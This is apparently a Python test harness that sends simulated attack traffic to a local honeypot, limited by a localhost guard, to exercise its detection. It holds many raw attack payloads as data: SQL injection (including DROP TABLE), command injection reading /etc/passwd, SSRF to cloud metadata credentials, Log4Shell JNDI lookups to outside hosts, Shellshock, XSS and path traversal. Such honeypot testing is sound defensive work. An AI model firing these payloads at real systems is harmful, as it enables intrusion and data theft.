"""Sends harmless multi-type attack scenarios to your local honeypot only."""

from __future__ import annotations

import argparse
import os
import socket
import time

LOCAL_HOSTS = frozenset({"127.0.0.1", "localhost", "::1"})

SCENARIOS: dict[str, list[bytes]] = {
    "directory": [
        b"GET /robots.txt HTTP/1.1\r\nHost: localhost\r\nUser-Agent: DirBuster-1.0\r\n\r\n",
        b"GET /.env HTTP/1.1\r\nHost: localhost\r\nUser-Agent: gobuster/3.6\r\n\r\n",
        b"GET /.git/config HTTP/1.1\r\nHost: localhost\r\nUser-Agent: nuclei/3.2\r\n\r\n",
        b"GET /.git/HEAD HTTP/1.1\r\nHost: localhost\r\nUser-Agent: ffuf/v2.1\r\n\r\n",
        b"GET /backup.zip HTTP/1.1\r\nHost: localhost\r\nUser-Agent: curl/8.5\r\n\r\n",
        b"GET /wp-admin HTTP/1.1\r\nHost: localhost\r\nUser-Agent: wpscan/3.8\r\n\r\n",
        b"GET /phpmyadmin HTTP/1.1\r\nHost: localhost\r\nUser-Agent: Nikto/2.5.0\r\n\r\n",
        b"GET /admin/config HTTP/1.1\r\nHost: localhost\r\nUser-Agent: python-requests/2.31\r\n\r\n",
        b"GET /.aws/credentials HTTP/1.1\r\nHost: localhost\r\nUser-Agent: nuclei/3.2\r\n\r\n",
        b"GET /.htpasswd HTTP/1.1\r\nHost: localhost\r\nUser-Agent: gobuster/3.6\r\n\r\n",
        b"GET /actuator/env HTTP/1.1\r\nHost: localhost\r\nUser-Agent: dirsearch/0.4\r\n\r\n",
    ],
    "ssrf": [
        b"GET /proxy?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/ HTTP/1.1\r\nHost: localhost\r\nUser-Agent: nuclei/3.2\r\n\r\n",
        b"GET /webhook?callback=http://metadata.google.internal/computeMetadata/v1/ HTTP/1.1\r\nHost: localhost\r\nUser-Agent: python-httpx/0.27\r\n\r\n",
        b"GET /fetch?target=file:///etc/passwd HTTP/1.1\r\nHost: localhost\r\nUser-Agent: curl/8.5\r\n\r\n",
        b"GET /render?dest=gopher://127.0.0.1:6379/_INFO HTTP/1.1\r\nHost: localhost\r\nUser-Agent: python-requests/2.31\r\n\r\n",
        b"POST /api/webhook HTTP/1.1\r\nHost: localhost\r\nUser-Agent: ssrfmap/1.0\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 39\r\n\r\nurl=http://127.0.0.1:8080/api/v1/users",
    ],
    "ssti": [
        b"GET /render?tpl=%7B%7B7*7%7D%7D HTTP/1.1\r\nHost: localhost\r\nUser-Agent: tplmap/0.5\r\n\r\n",
        b"GET /greet?name=%7B%7Bconfig.__class__.__init__.__globals__%7D%7D HTTP/1.1\r\nHost: localhost\r\nUser-Agent: python-requests/2.31\r\n\r\n",
        b"GET /search?q=${jndi:ldap://198.51.100.55:1389/Exploit} HTTP/1.1\r\nHost: localhost\r\nUser-Agent: ${jndi:rmi://203.0.113.10:1099/a}\r\n\r\n",
        b"GET /view?expr=%23%7BT(java.lang.Runtime).getRuntime()%7D HTTP/1.1\r\nHost: localhost\r\nUser-Agent: nuclei/3.2\r\n\r\n",
    ],
    "api_abuse": [
        b"GET /api/v1/admin HTTP/1.1\r\nHost: localhost\r\nUser-Agent: ffuf/v2.1\r\nX-Original-URL: /admin/config\r\n\r\n",
        b"GET /api/profile?jwt=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJyb2xlIjoiYWRtaW4ifQ. HTTP/1.1\r\nHost: localhost\r\nUser-Agent: curl/8.5\r\n\r\n",
        b"POST /graphql HTTP/1.1\r\nHost: localhost\r\nUser-Agent: python-requests/2.31\r\nContent-Type: application/json\r\nContent-Length: 42\r\n\r\n{\"query\":\"{__schema{types{name}}}\"}",
        b"POST /api/users/update HTTP/1.1\r\nHost: localhost\r\nUser-Agent: dalfox/2.9\r\nContent-Type: application/json\r\nContent-Length: 44\r\n\r\n{\"__proto__\":{\"is_admin\":true},\"user\":\"op\"}",
    ],
    "sqli": [
        b"GET /search?q=1'+OR+1%3D1-- HTTP/1.1\r\nHost: localhost\r\nUser-Agent: sqlmap/1.8\r\nX-Forwarded-For: 198.51.100.42\r\n\r\n",
        b"GET /users?id=1'+UNION+SELECT+username,password+FROM+users-- HTTP/1.1\r\nHost: localhost\r\nUser-Agent: sqlmap/1.8\r\n\r\n",
        b"GET /items?q=1%2527%2520OR%25201%253D1-- HTTP/1.1\r\nHost: localhost\r\nUser-Agent: python-httpx/0.27\r\n\r\n",
        b"GET /orders?sort=1%20UnIoN/**/SeLeCt%201,2,3-- HTTP/1.1\r\nHost: localhost\r\nUser-Agent: sqlmap/1.8\r\n\r\n",
        b"GET /reports?id=1+AND+SLEEP(5) HTTP/1.1\r\nHost: localhost\r\nUser-Agent: sqlmap/1.8\r\n\r\n",
        b"GET /records?id=1;+DROP+TABLE+users HTTP/1.1\r\nHost: localhost\r\nUser-Agent: curl/8.5\r\n\r\n",
        (
            b"POST /search HTTP/1.1\r\nHost: localhost\r\nUser-Agent: sqlmap/1.8\r\n"
            b"Content-Type: application/x-www-form-urlencoded\r\nContent-Length: 14\r\n\r\nq=1'+or+1%3D1-"
        ),
    ],
    "xss": [
        b"GET /q?x=%3Cscript%3Ealert(1)%3C/script%3E HTTP/1.1\r\nHost: localhost\r\nUser-Agent: Mozilla/5.0\r\n\r\n",
        b"GET /profile?bio=%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E HTTP/1.1\r\nHost: localhost\r\nUser-Agent: nuclei/3.2\r\n\r\n",
        b"GET /widget?svg=%3Csvg%20onload%3Dalert(1)%3E HTTP/1.1\r\nHost: localhost\r\nUser-Agent: Mozilla/5.0\r\n\r\n",
        b"GET /redirect?next=javascript:alert(document.domain) HTTP/1.1\r\nHost: localhost\r\nUser-Agent: curl/8.5\r\n\r\n",
        b"GET /q?x=%253CScRiPt%253Eprompt(1)%253C/ScRiPt%253E HTTP/1.1\r\nHost: localhost\r\nUser-Agent: python-requests/2.31\r\n\r\n",
        b"GET /comment?msg=%26lt;script%26gt;alert(1)%26lt;/script%26gt; HTTP/1.1\r\nHost: localhost\r\nReferer: https://evil.example/%3Cscript%3E\r\n\r\n",
    ],
    "traversal": [
        b"GET /static/..%2f..%2fetc/passwd HTTP/1.1\r\nHost: localhost\r\nUser-Agent: curl/8.5\r\n\r\n",
        b"GET /download?file=..%252f..%252fwindows%252fwin.ini HTTP/1.1\r\nHost: localhost\r\nUser-Agent: python-requests/2.31\r\n\r\n",
        b"GET /view?p=....//....//etc/shadow HTTP/1.1\r\nHost: localhost\r\nUser-Agent: nuclei/3.2\r\n\r\n",
        b"GET /debug?proc=/proc/self/environ HTTP/1.1\r\nHost: localhost\r\nUser-Agent: wfuzz/3.1\r\n\r\n",
    ],
    "command": [
        b"GET /run?cmd=%3Bid%3Bcat+/etc/passwd HTTP/1.1\r\nHost: localhost\r\nUser-Agent: curl/8.5\r\n\r\n",
        b"GET /ping?host=127.0.0.1+%26%26+whoami HTTP/1.1\r\nHost: localhost\r\nUser-Agent: python-requests/2.31\r\n\r\n",
        b"GET /diag?arg=%60id%60 HTTP/1.1\r\nHost: localhost\r\nUser-Agent: Go-http-client/2.0\r\n\r\n",
        b"GET /shell?exec=$(uname%20-a) HTTP/1.1\r\nHost: localhost\r\nUser-Agent: nuclei/3.2\r\n\r\n",
        b"GET /bypass?c=cat%24IFS/etc/passwd HTTP/1.1\r\nHost: localhost\r\nUser-Agent: () { :;}; echo shellshock\r\n\r\n",
        (
            b"POST /api/tools HTTP/1.1\r\nHost: localhost\r\nUser-Agent: curl/8.5\r\n"
            b"Content-Type: application/x-www-form-urlencoded\r\nContent-Length: 21\r\n\r\ntarget=host;+/bin/sh+"
        ),
    ],
    "bruteforce": [
        b"POST /login HTTP/1.1\r\nHost: localhost\r\nUser-Agent: hydra/9.5\r\nContent-Length: 31\r\n\r\nusername=admin&password=fake123",
        b"POST /login HTTP/1.1\r\nHost: localhost\r\nUser-Agent: hydra/9.5\r\nContent-Length: 30\r\n\r\nusername=root&password=fake456",
        b"POST /wp-login.php HTTP/1.1\r\nHost: localhost\r\nUser-Agent: wpscan/3.8\r\nContent-Length: 31\r\n\r\nlog=administrator&pwd=fake789",
        b"POST /admin/login HTTP/1.1\r\nHost: localhost\r\nUser-Agent: python-requests/2.31\r\nContent-Length: 30\r\n\r\nusername=backup&password=test0",
        b"POST /login HTTP/1.1\r\nHost: localhost\r\nUser-Agent: hydra/9.5\r\nContent-Length: 32\r\n\r\nusername=postgres&password=test1",
        b"POST /login HTTP/1.1\r\nHost: localhost\r\nUser-Agent: hydra/9.5\r\nContent-Length: 30\r\n\r\nusername=devops&password=test2",
    ],
    "endpoint": [
        f"GET {p} HTTP/1.1\r\nHost: localhost\r\nUser-Agent: ffuf/v2.1\r\n\r\n".encode("ascii")
        for p in (
            "/api/v1/debug",
            "/api/v2/users",
            "/graphql",
            "/actuator/env",
            "/swagger.json",
            "/openapi.json",
            "/metrics",
            "/healthz",
            "/server-status",
            "/console",
            "/internal/config",
            "/backup/db.sql",
            "/v1/secrets",
            "/test-endpoint-1",
            "/test-endpoint-2",
            "/test-endpoint-3",
            "/test-endpoint-4",
            "/test-endpoint-5",
        )
    ],
    "suspicious": [
        b"TRACE / HTTP/1.1\r\nHost: localhost\r\nUser-Agent: Nikto/2.5.0\r\n\r\n",
        b"GET / HTTP/1.1\r\nUser-Agent: sqlmap/1.8\r\n\r\n",
        b"GET / HTTP/1.1\r\nHost: localhost\r\nUser-Agent: gobuster/3.6\r\nContent-Length: 5\r\nTransfer-Encoding: chunked\r\n\r\n",
    ],
    "multivector": [
        (
            b"POST /search?q=1'+UNION+SELECT+password+FROM+users--&next=%3Cscript%3Ealert(1)%3C/script%3E HTTP/1.1\r\n"
            b"Host: localhost\r\nUser-Agent: sqlmap/1.8\r\nX-Forwarded-For: 203.0.113.77\r\n"
            b"Content-Length: 47\r\n\r\nfile=..%2f..%2fetc/passwd&cmd=%3Bid%3Bwhoami"
        ),
    ],
    "vpn_evasion": [
        (
            b"GET /console HTTP/1.1\r\nHost: localhost\r\n"
            b"User-Agent: Mozilla/5.0 (Windows NT 10.0; rv:120.0) Gecko/20100101 Firefox/120.0\r\n"
            b"Accept-Language: en-US,en;q=0.5\r\n"
            b"Via: 1.1 privoxy-exit-04\r\n"
            b"X-Forwarded-For: 192.168.1.44, 198.51.100.88\r\n\r\n"
        ),
        (
            b"POST /console HTTP/1.1\r\nHost: localhost\r\n"
            b"User-Agent: Mozilla/5.0 (Windows NT 10.0; rv:120.0) Gecko/20100101 Firefox/120.0\r\n"
            b"Accept-Language: en-US,en;q=0.5\r\n"
            b"Forwarded: for=10.8.0.14;proto=https;by=203.0.113.99\r\n"
            b"Content-Type: application/x-www-form-urlencoded\r\nContent-Length: 14\r\n\r\ncmd=;id;whoami"
        ),
        (
            b"GET /search?q=1'+OR+1%3D1-- HTTP/1.1\r\nHost: localhost\r\n"
            b"User-Agent: Mozilla/5.0 (Windows NT 10.0; rv:120.0) Gecko/20100101 Firefox/120.0\r\n"
            b"Accept-Language: en-US,en;q=0.5\r\n"
            b"X-Real-IP: 185.220.101.42\r\n"
            b"Via: 1.1 tor-relay-exit\r\n"
            b"Cookie: hp_decoy_sid=vpn_rotated_session_01\r\n\r\n"
        ),
    ],
    "normal": [
        b"GET / HTTP/1.1\r\nHost: localhost\r\nUser-Agent: Mozilla/5.0\r\n\r\n",
        b"GET /search?q=select+a+laptop HTTP/1.1\r\nHost: localhost\r\nUser-Agent: Mozilla/5.0\r\n\r\n",
        b"GET /blog/intro-to-sql HTTP/1.1\r\nHost: localhost\r\nUser-Agent: Mozilla/5.0\r\n\r\n",
        b"GET /about?name=O'Brien HTTP/1.1\r\nHost: localhost\r\nUser-Agent: Mozilla/5.0\r\n\r\n",
    ],
}

# Preserve combined "injection" alias cleanly
SCENARIOS["injection"] = [*SCENARIOS["sqli"], *SCENARIOS["xss"]]

DECOY_PORTS = tuple(
    int(p.strip())
    for p in os.getenv("DECOY_PORTS", "2121,2222,2323,3307,6380,8081,8443,9201").split(",")
    if p.strip()
)


def send_raw(host: str, port: int, payload: bytes) -> tuple[int, str]:
    if host not in LOCAL_HOSTS:
        raise ValueError("Safety guard: simulate_attacks only targets localhost.")
    with socket.create_connection((host, port), timeout=3) as sock:
        sock.sendall(payload)
        sock.settimeout(2)
        chunks: list[bytes] = []
        while True:
            try:
                part = sock.recv(4096)
                if not part:
                    break
                chunks.append(part)
                if sum(len(c) for c in chunks) >= 8192:
                    break
            except OSError:
                break
    raw = b"".join(chunks).decode("utf-8", errors="replace")
    status = 0
    if raw.startswith("HTTP/1.1 "):
        try:
            status = int(raw.split(" ", 2)[1])
        except (ValueError, IndexError):
            status = 0
    return status, raw


def send(host: str, port: int, payload: bytes) -> int:
    status, _ = send_raw(host, port, payload)
    return status


def run_honeytoken_scenario(host: str, port: int, *, delay: float = 0.03) -> list[dict]:
    """Visit decoy lures, capture hp_decoy_sid trap cookie, then echo it on a follow-up probe."""
    samples: list[dict] = []
    for path in ("/robots.txt", "/api/v1/users"):
        req = f"GET {path} HTTP/1.1\r\nHost: localhost\r\nUser-Agent: nuclei/3.2\r\n\r\n".encode("ascii")
        st, _ = send_raw(host, port, req)
        samples.append({"scenario": "honeytoken", "method": "GET", "target": path, "status": st})
        if delay > 0:
            time.sleep(delay)

    login_req = b"GET /wp-login.php HTTP/1.1\r\nHost: localhost\r\nUser-Agent: wpscan/3.8\r\n\r\n"
    st, raw_resp = send_raw(host, port, login_req)
    samples.append({"scenario": "honeytoken", "method": "GET", "target": "/wp-login.php", "status": st})

    trap_cookie = "hp_decoy_sid=trap_fallback"
    for line in raw_resp.split("\r\n"):
        if line.lower().startswith("set-cookie:") and "hp_decoy_sid=" in line:
            trap_cookie = line.split(":", 1)[1].strip().split(";", 1)[0]
            break

    if delay > 0:
        time.sleep(delay)

    follow_req = (
        f"GET /.env HTTP/1.1\r\nHost: localhost\r\nUser-Agent: wpscan/3.8\r\nCookie: {trap_cookie}\r\n\r\n"
    ).encode("ascii")
    st, _ = send_raw(host, port, follow_req)
    samples.append({"scenario": "honeytoken", "method": "GET", "target": "/.env (trap cookie)", "status": st})

    for canary_path in (
        "/.aws/credentials",
        "/latest/meta-data/iam/security-credentials/honeygrid-decoy-role",
    ):
        req = f"GET {canary_path} HTTP/1.1\r\nHost: localhost\r\nUser-Agent: pacu-canary/1.0\r\n\r\n".encode("ascii")
        st, _ = send_raw(host, port, req)
        samples.append({"scenario": "honeytoken", "method": "GET", "target": canary_path, "status": st})
        if delay > 0:
            time.sleep(delay)

    replay_req = (
        b"POST /api/status?canary=AKIA_DECOY_HONEYGRID_0000 HTTP/1.1\r\n"
        b"Host: localhost\r\nUser-Agent: curl/8.5\r\n"
        b"Content-Type: application/x-www-form-urlencoded\r\nContent-Length: 39\r\n\r\n"
        b"probe_id=HONEYTOKEN_DECOY_0000_DO_NOT_USE"
    )
    st, _ = send_raw(host, port, replay_req)
    samples.append({"scenario": "honeytoken", "method": "POST", "target": "/api/status (canary replay)", "status": st})
    return samples


def _tls_sni_client_hello(host_name: str = "internal-vault.decoy.local") -> bytes:
    hb = host_name.encode("ascii")
    sni_entry = b"\x00" + len(hb).to_bytes(2, "big") + hb
    sni_list = len(sni_entry).to_bytes(2, "big") + sni_entry
    ext = b"\x00\x00" + len(sni_list).to_bytes(2, "big") + sni_list
    exts = len(ext).to_bytes(2, "big") + ext
    body = b"\x03\x03" + (b"\x21" * 32) + b"\x00\x00\x02\x13\x01\x01\x00" + exts
    hs = b"\x01" + len(body).to_bytes(3, "big") + body
    return b"\x16\x03\x01" + len(hs).to_bytes(2, "big") + hs


_PORT_PROBES: dict[int, bytes] = {
    2121: b"USER admin\r\n",
    2222: b"SSH-2.0-libssh_0.10.4\r\n",
    2323: b"root\r\n",
    3307: b"\x0f\x00\x00\x01ping-decoy",
    6380: b"CONFIG GET *\r\n",
    8081: b"CONNECT internal-db:5432 HTTP/1.1\r\nHost: internal-db:5432\r\n\r\n",
    8443: _tls_sni_client_hello("internal-vault.decoy.local"),
    9201: b"GET /_cat/indices HTTP/1.1\r\nHost: localhost\r\nUser-Agent: nuclei/3.2\r\n\r\n",
}


_BANNER_FIRST_PORTS = frozenset({2121, 2222, 2323, 3307})


def sweep_decoy_ports(host: str, *, delay: float = 0.03) -> list[dict]:
    if host not in LOCAL_HOSTS:
        raise ValueError("Safety guard: simulate_attacks only targets localhost.")
    results: list[dict] = []
    for port in DECOY_PORTS:
        connected = False
        banner = ""
        try:
            with socket.create_connection((host, port), timeout=1.5) as sock:
                connected = True
                sock.settimeout(0.45)
                probe = _PORT_PROBES.get(port, b"HELLO honeygrid-probe\r\n")
                if port in _BANNER_FIRST_PORTS:
                    try:
                        pre = sock.recv(256)
                        if pre:
                            banner = pre.decode("latin-1", errors="replace").strip()[:80]
                    except OSError:
                        pass
                    if probe:
                        sock.sendall(probe)
                else:
                    if probe:
                        sock.sendall(probe)
                try:
                    post = sock.recv(256)
                    if post and not banner:
                        banner = post.decode("latin-1", errors="replace").strip()[:80]
                except OSError:
                    pass
        except OSError:
            connected = False
        results.append({"port": port, "connected": connected, "banner": banner})
        if delay > 0:
            time.sleep(delay)
    return results


def run_scenario(
    host: str = "127.0.0.1",
    port: int = 8080,
    scenario: str = "all",
    *,
    delay: float = 0.025,
) -> dict:
    """Execute one named scenario (or 'all') against localhost and return a summary."""
    if host not in LOCAL_HOSTS:
        raise ValueError("Safety guard: simulate_attacks only targets localhost.")

    sent: list[dict] = []
    port_results: list[dict] = []

    if scenario == "portscan":
        port_results = sweep_decoy_ports(host, delay=delay)
    elif scenario in ("honeytoken", "canary"):
        sent = run_honeytoken_scenario(host, port, delay=delay)
    else:
        if scenario == "all":
            keys = [
                "directory",
                "sqli",
                "xss",
                "ssrf",
                "ssti",
                "api_abuse",
                "traversal",
                "command",
                "bruteforce",
                "endpoint",
                "suspicious",
                "multivector",
                "vpn_evasion",
                "normal",
            ]
        else:
            keys = [scenario]

        for key in keys:
            if key not in SCENARIOS:
                raise ValueError(f"Unknown scenario: {key}")
            for payload in SCENARIOS[key]:
                status = send(host, port, payload)
                parts = payload.split(b" ")
                sent.append(
                    {
                        "scenario": key,
                        "method": parts[0].decode("ascii", errors="replace"),
                        "target": parts[1].decode("ascii", errors="replace"),
                        "status": status,
                    }
                )
                if delay > 0:
                    time.sleep(delay)

        if scenario == "all":
            sent.extend(run_honeytoken_scenario(host, port, delay=delay))
            port_results = sweep_decoy_ports(host, delay=delay)

    return {
        "scenario": scenario,
        "requests_sent": len(sent),
        "decoy_ports_probed": len(port_results),
        "decoy_ports_connected": sum(1 for r in port_results if r["connected"]),
        "samples": sent[:16],
        "port_results": port_results,
    }


def main() -> None:
    parser = argparse.ArgumentParser(description="Send harmless local honeypot probes")
    parser.add_argument("--host", default="127.0.0.1")
    parser.add_argument("--port", type=int, default=8080)
    parser.add_argument("--delay", type=float, default=0.025)
    parser.add_argument(
        "--scenario",
        choices=["all", *SCENARIOS.keys(), "honeytoken", "canary", "portscan"],
        default="all",
        help="Named probe scenario to execute against localhost only",
    )
    parser.add_argument("--list", action="store_true", help="List available scenarios and exit")
    args = parser.parse_args()

    if args.list:
        for name, items in SCENARIOS.items():
            print(f"{name}: {len(items)} request(s)")
        print("honeytoken: 7 request(s) (robots + fake API + wp-login + trap cookie + AWS/IMDS canary replay)")
        print("canary: alias for honeytoken")
        print(f"portscan: {len(DECOY_PORTS)} interactive decoy TCP services {DECOY_PORTS}")
        return

    summary = run_scenario(args.host, args.port, args.scenario, delay=args.delay)
    print(
        f"Scenario '{summary['scenario']}' complete: "
        f"{summary['requests_sent']} HTTP probe(s), "
        f"{summary['decoy_ports_connected']}/{summary['decoy_ports_probed']} decoy TCP port(s) connected."
    )


if __name__ == "__main__":
    main()
